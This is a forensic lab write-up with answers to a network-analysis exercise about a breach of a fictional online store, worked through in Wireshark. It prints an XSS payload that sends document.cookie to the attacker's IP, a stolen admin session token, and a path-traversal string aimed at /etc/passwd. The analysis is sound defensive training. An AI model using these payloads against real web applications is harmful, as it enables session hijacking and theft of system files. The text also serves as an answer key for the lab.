![RetailBreach cover](images/RetailBreach_Cover.png)
# RetailBreach Lab Write-up

## Scenario

As a cybersecurity analyst at ShopSphere, an online retail platform, you play a key role in safeguarding the digital storefront and ensuring a secure shopping experience for millions of users worldwide. Your expertise is crucial in identifying vulnerabilities and protecting the company's assets and customer information from potential threats.

Following an unusual pattern of administrative logins late at night, the cybersecurity team has been prompted to launch an investigation. These unusual logins hint at a potential breach alongside incoming customer complaints regarding account anomalies.

Your task is to analyze the network traffic captured to identify the nature and source of the potential breach. Your findings will be crucial in mitigating the impact of the breach and fortifying ShopSphere's defenses against future attacks.

## Tools

- Wireshark
- NetworkMiner
- Brim

When we start up the lab, we are presented with the following:

![Lab desktop](images/image1.png)

We're on a Linux system with a folder called "Start here". Makes sense that we... start there. When we open it, we see the following:

![Start here folder](images/image2.png)

The Artifacts folder contains a singular file called "RetailBreach.pcap", which is the file we're going to be analyzing for this lab.

The Tools folder contains quite a set of tools that we can use, including some additional tools that weren't listed in the lab description:

![Tools folder, part 1](images/image3.png)

![Tools folder, part 2](images/image4.png)

Lastly, there's a README.txt file in the root. The readme file tells us the following:

- Scenario description, as outlined above
- Information on the artifact folder
- Information about the tools that we can use
- A note that states the following:

> *All of the tools provided in the lab offer a comprehensive set of options for completing the lab tasks and there is no need for additional tools.*

It seems that everything we need is in the "Start here" folder. Let's begin cracking down the questions then.

## Walkthrough

We will be using **Wireshark** for this analysis, feel free to use any tool you are comfortable with!

### Q1

**Identifying an attacker's IP address is crucial for mapping the attack's extent and planning an effective response. What is the attacker's IP address?**

As usual when analyzing packet captures, a helpful first step is to gain an overview of the situation. This includes identifying the endpoints involved, the protocols in use, and other relevant details. Since the question specifically asks for the attacker's IP address, starting by analyzing the present endpoints would be a logical approach.

To achieve this, load the *RetailBreach.pcap* file in **Wireshark** and open the *Endpoints* statistics window as follows:

1. Open Wireshark and load the *RetailBreach.pcap* file by navigating to *File* ➝ *Open* and selecting the capture file.
2. Once the capture is loaded, go to the *Statistics* menu at the top of the Wireshark window.
3. From the *Statistics* menu, select *Endpoints*. This will open the *Endpoint Statistics* window.
4. In the *Endpoint Statistics* window, you'll be able to see a list of all the endpoints involved in the capture, including IP addresses, protocols, and other relevant information.

![Endpoints window, step 1](images/image5.png)

![Endpoints window, step 2](images/image6.png)

From the packet capture, we observe three IP addresses: **73.124.17.52**, **111.224.180.128**, and **135.143.142.5**. Based on the context of the case, we know there is an online web platform that may have been exploited by an attacker. Out of the three IP addresses, two are likely related to the incident — one for the platform's server and the other for the attacker. We can reasonably assume that the first two IPs, **73.124.17.52** and **111.224.180.128**, are associated with the platform and the attacker, as most of the communication observed is between these two addresses. To confirm this assumption and determine which IP corresponds to which entity, we need to further inspect the traffic.

A quick examination of the HTTP traffic reveals that **73.124.17.52** is a web server, as it is handling the incoming requests. Therefore, we can conclude that **111.224.180.128** is likely the attacker's IP address.

**Answer:** `111.224.180.128`

### Q2

**The attacker used a directory brute-forcing tool to discover hidden paths. Which tool did the attacker use to perform the brute-forcing?**

Directory brute-forcing is a web attack where attackers attempt to uncover hidden or restricted directories and files on a web server by systematically guessing their names, often with the help of a wordlist. The attack relies heavily on automation, with the attacker testing a large number of directory and file names and looking for valid responses, such as an HTTP 200 OK status.

Many directory brute-forcing tools use a custom User-Agent that doesn't strictly adhere to the format used by standard web browsers. To inspect the User-Agent in requests originating from the attacker's IP address, we can filter for HTTP requests from that specific IP. This can be done using the following filter: `ip.src==111.224.180.128 and http`

Right-click any of the displayed packets and select "Follow HTTP Stream." Upon inspection, we notice a common User-Agent value in all of these requests: gobuster. A quick search on Google reveals that this is the User-Agent associated with the open-source [gobuster](https://github.com/OJ/gobuster/blob/master/libgobuster/helpers.go#L91) tool.

![HTTP requests from the attacker](images/image7.png)

![gobuster User-Agent in the HTTP stream](images/image8.png)

**Answer:** `gobuster`

### Q3

**Cross-Site Scripting (XSS) allows attackers to inject malicious scripts into web pages viewed by users. Can you specify the XSS payload that the attacker used to compromise the integrity of the web application?**

*Cross-Site Scripting (XSS)* is a web application vulnerability where attackers inject malicious scripts into web pages. When users visit these pages, the scripts are executed by their browsers. Typically, attackers inject these harmful scripts through vulnerable input forms, URLs, or other data entry points. To detect injected JavaScript code, we can apply various filters. One such filter is searching for the word "*script*" within an HTTP request, as shown below: `ip.src==111.224.180.128 and http contains "script"`

![Filter results for "script"](images/image9.png)

From the previous output, we observe that all the HTTP requests use the GET method, except for the last one, which utilizes POST on the */reviews.php* endpoint. By following this HTTP stream to examine the request details, we can identify the URL-encoded JavaScript script used by the attacker.

![POST request to /reviews.php](images/image10.png)

![URL-encoded payload in the HTTP stream](images/image11.png)

We can then use **CyberChef** to quickly decode the script, resulting in the following decoded output: `<script>fetch('http://111.224.180.128/' + document.cookie);</script>` which is designed to steal users' session cookies. A *session cookie* is a small piece of data that's used to maintain a user's session while interacting with a website. It usually contains a unique identifier, known as the *session ID*, which allows servers to recognize users and associate them with the appropriate session data.

![Decoded payload in CyberChef](images/image12.png)

**Answer:** `<script>fetch('http://111.224.180.128/'+document.cookie);</script>`

### Q4

**Pinpointing the exact moment an admin user encounters the injected malicious script is crucial for understanding the timeline of a security breach. Can you provide the UTC timestamp when the admin user first visited the page containing the injected malicious script?**

Earlier, we identified that the packet capture contains three IP addresses: one for the platform server and another for the attacker. The third IP, 135.143.142.5, must belong to the administrator. To determine the timestamp when the administrator accessed the infected */reviews.php* page, we can apply a Wireshark filter to display all HTTP traffic from the admin's IP address that includes */reviews.php* in the request.

Remember earlier that we found out the packet capture contains 3 IP addresses, 2 of them are for the platform server and the attacker, the third, 135.143.142.5, must be the admin's IP address. To figure out the timestamp the administrator visited the infected /reviews.php page, we can use a Wireshark filter to display all HTTP traffic coming from the admin's IP address that have /reviews.php in the request: `ip.src!=111.224.180.128 and http contains "reviews.php"`

![Filter results for reviews.php](images/image13.png)

Going to follow the HTTP stream, we find the first date.

![HTTP stream of the admin's request](images/image14.png)

![Timestamp of the admin's first visit](images/image15.png)

**Answer:** `2024-03-29 12:09`

### Q5

**The theft of a session token through XSS is a serious security breach that allows unauthorized access. Can you provide the session token that the attacker acquired and used for this unauthorized access?**

A *session token* is a unique identifier that is used to track and maintain a user's session in a web application after they have been authenticated. It enables the server to recognize the user without requiring them to re-authenticate with each request. Since the injected JavaScript code was designed to steal users' session cookies and the administrator visited the vulnerable page, we can retrieve the administrator's token, which was stolen by the injected code, from the HTTP headers. To do this, select the previous packet, No. 10106, and click *Follow HTTP Stream*.

![Session token in the HTTP stream](images/image16.png)

**Admin:** `lqkctf24s9h9lg67teu8uevn3q`

### Q6

**Identifying which scripts have been exploited is crucial for mitigating vulnerabilities in a web application. What is the name of the script that was exploited by the attacker?**

Given that the injected code was intended to steal users' tokens and the administrator's token was compromised, it is reasonable to assume that the attacker used the stolen token to exploit the platform later. To investigate the attacker's actions, we can filter all HTTP requests made by the attacker after packet number *10106* (the administrator's packet) and analyze the attacker's behavior: `ip.src==111.224.180.128 and http and frame.number > 10106`

![Attacker requests after packet 10106](images/image17.png)

Go to the following HTTP stream and we find the script.

![HTTP stream of the attacker's requests](images/image18.png)

There are only a few requests, but the last three are all directed to the */log\_viewer.php* page. The final request contains an unusual URL parameter, `file=../../../../../etc/passwd`, which appears to be an attempt at a path traversal attack. To investigate further, we can follow the HTTP stream of this packet. A *path traversal* attack is a type of security vulnerability that allows an attacker to access files and directories that are outside the webserver's root directory.

![Path traversal response](images/image19.png)

We can confirm that the **log\_viewer.php** script is vulnerable to a path traversal attack.

**Answer:** `log_viewer.php`

### Q7

**Exploiting vulnerabilities to access sensitive system files is a common tactic used by attackers. Can you identify the specific payload the attacker used to access a sensitive system file?**

Based on the previous observations, we can observe that the payload used by the attacker was

**Answer:** `../../../../../etc/passwd`

## Conclusion

This lab revealed the following:

- First, the attacker used Directory Brute-forcing to locate all sorts of files on the system
- Then, the attacker was able to inject a script into the web application which an admin user later accessed
- The attacker then was able to use the cookie to gain access to the system. What happened afterwards? That's for the other analysts to find out ;-)

## Completion

![CyberDefenders completion badge: RetailBreach Lab, Network Forensics, Easy](images/completion-badge.png)
